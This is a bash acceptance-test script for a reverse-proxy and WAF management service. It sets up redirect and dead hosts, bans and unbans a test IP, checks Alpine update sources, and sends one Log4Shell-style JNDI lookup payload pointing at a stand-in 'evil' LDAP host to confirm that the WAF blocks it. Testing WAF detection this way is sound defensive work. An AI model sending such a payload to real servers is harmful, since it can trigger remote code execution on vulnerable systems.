#!/usr/bin/env bash
source "$(dirname "$0")/lib.sh"
set +e
export PATH="$HOME/.bun/bin:$PATH"
cd "$REPO"
login; pass "login"
tls='"certificateId":null,"sslForced":false,"http3":false,"hstsEnabled":false,"hstsSubdomains":false'
echo "=== T4.3 fixtures: a redirection host, a dead host, and HTTP→HTTPS on acceptance.test (has a certificate)"
api POST /redirection-hosts "{\"domainNames\":[\"redir.acceptance.test\"],\"forwardScheme\":\"https\",\"forwardDomainName\":\"example.test\",\"forwardHttpCode\":301,\"preservePath\":true,$tls,\"blockExploits\":false,\"advancedConfig\":\"\",\"enabled\":true}" > "$LOGS/p4-redir.json"
REDIR=$(bun -e 'const r=await Bun.stdin.json(); console.log(r.item?.id ?? "")' < "$LOGS/p4-redir.json"); echo "redirection host id $REDIR ($(bun -e 'const r=await Bun.stdin.json(); console.log(r.apply?.status ?? JSON.stringify(r).slice(0,200))' < "$LOGS/p4-redir.json"))"
api POST /dead-hosts "{\"domainNames\":[\"dead.acceptance.test\"],$tls,\"advancedConfig\":\"\",\"enabled\":true}" > "$LOGS/p4-dead.json"
DEAD=$(bun -e 'const r=await Bun.stdin.json(); console.log(r.item?.id ?? "")' < "$LOGS/p4-dead.json"); echo "dead host id $DEAD ($(bun -e 'const r=await Bun.stdin.json(); console.log(r.apply?.status ?? JSON.stringify(r).slice(0,200))' < "$LOGS/p4-dead.json"))"
host_input 1 > "$LOGS/p4-host1.json"; ORIG1=$(cat "$LOGS/p4-host1.json")
FORCED=$(printf '%s' "$ORIG1" | bun -e 'const i=await Bun.stdin.json(); i.sslForced=true; console.log(JSON.stringify(i))')
api PATCH /proxy-hosts/1 "$FORCED" | bun -e 'const r=await Bun.stdin.json(); console.log("acceptance.test sslForced:", r.item?.sslForced, r.apply?.status)'
docker compose -f compose.yaml -f compose.dev.yaml exec -T npc /usr/local/sbin/nginx -t -c /etc/nginx/nginx.conf 2>&1 | tail -2
net_up; upstream_up
code() { pubcurl "$1" -o /dev/null -w '%{http_code}' "http://198.18.22.2:80${2:-/}" 2>/dev/null; }
probe() { printf '%-30s proxy=%s redirect=%s dead=%s forced-https=%s acme=%s\n' "$1" "$(code t27.acceptance.test)" "$(code redir.acceptance.test)" "$(code dead.acceptance.test)" "$(code acceptance.test)" "$(code redir.acceptance.test /.well-known/acme-challenge/p4-probe)"; }
probe "before ban (198.18.22.7):"
api POST /security/decisions '{"value":"198.18.22.7","duration":"3m","type":"ban","reason":"P4 acceptance ban"}' > "$LOGS/p4-ban.json" && echo "ban added"
sleep 15; probe "banned (198.18.22.7):"
api POST /security/decisions/unban '{"value":"198.18.22.7"}' > /dev/null 2>&1 || api POST /security/decisions/unban '{"address":"198.18.22.7"}' > /dev/null 2>&1; sleep 15; probe "after unban:"
echo "=== T4.3 alert host: one AppSec payload against t27.acceptance.test in block mode"
host_input 4 > "$LOGS/p4-host4.json"; ORIG4=$(cat "$LOGS/p4-host4.json")
BLOCK=$(printf '%s' "$ORIG4" | bun -e 'const i=await Bun.stdin.json(); i.wafMode="block"; console.log(JSON.stringify(i))')
api PATCH /proxy-hosts/4 "$BLOCK" | bun -e 'const r=await Bun.stdin.json(); console.log("t27 waf:", r.item?.wafMode, r.apply?.status)'
sleep 3; echo "payload -> $(pubcurl t27.acceptance.test -o /dev/null -w '%{http_code}' -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/)"
for i in $(seq 1 12); do sleep 5; n=$(api GET '/security/alerts?perPage=20' | bun -e 'const r=await Bun.stdin.json(); const items=r.items??r; console.log(items.filter(a=>a.hostId===4).length)'); [ "$n" -ge 1 ] && break; done
api GET '/security/alerts?perPage=5' | bun -e 'const r=await Bun.stdin.json(); for (const a of (r.items??r).slice(0,3)) console.log("alert", a.id, "| scenario", a.scenario, "| hostId", a.hostId, "| hostName", a.hostName)'
api PATCH /proxy-hosts/4 "$ORIG4" > /dev/null && api PATCH /proxy-hosts/1 "$ORIG1" > /dev/null && echo "hosts 1 and 4 restored"
api DELETE "/redirection-hosts/$REDIR" > /dev/null; api DELETE "/dead-hosts/$DEAD" > /dev/null; echo "test hosts removed"
api POST /security/decisions/unban '{"value":"198.18.22.7"}' > /dev/null 2>&1; net_down; docker rm -f npc-t27-upstream > /dev/null 2>&1
echo "=== T4.2 Alpine sources"
api POST /updates/check '{"source":"alpine.main.x86_64"}' | bun -e 'const r=await Bun.stdin.json(); for (const x of r.results) console.log(" ", x.name, x.status, "rel", x.releases, x.error ?? "")'
api POST /updates/check '{"source":"alpine.main.aarch64"}' | bun -e 'const r=await Bun.stdin.json(); for (const x of r.results) console.log(" ", x.name, x.status, "rel", x.releases, x.error ?? "")'
api GET /updates/sources | bun -e 'const s=await Bun.stdin.json(); const items=s.items; console.log("sources:", items.length, "| github:", items.filter(x=>x.kind.startsWith("github")).length, "| alpine:", items.filter(x=>x.kind==="alpine_apkindex").map(x=>x.name+"="+x.lastStatus).join(" "), "| retired github rows left:", items.filter(x=>/^github\.(musl|libgcc|libstdcxx|ca-certificates|tzdata)$/.test(x.name)).length)'
api GET /updates/inventory | bun -e 'const i=await Bun.stdin.json(); for (const c of ["musl","libgcc","libstdcxx","ca-certificates","tzdata","libgcc-arm64"]) { const x=i.items.find(x=>x.component===c); console.log(" ", c.padEnd(14), String(x?.version).padEnd(12), "->", String(x?.latestVersion).padEnd(12), "newer", x?.newer, "|", (x?.sources??[]).join(",")); }'
api GET '/updates/releases?newerOnly=true&perPage=100' | bun -e 'const p=await Bun.stdin.json(); const os=p.items.filter(r=>/^(musl|libgcc|libstdcxx|ca-certificates|tzdata)/.test(r.component)); console.log("newer OS-component rows:", os.length, os.map(r=>r.component+"@"+r.version).join(" "))'
echo "P4 WAVE1 CHECKS DONE"
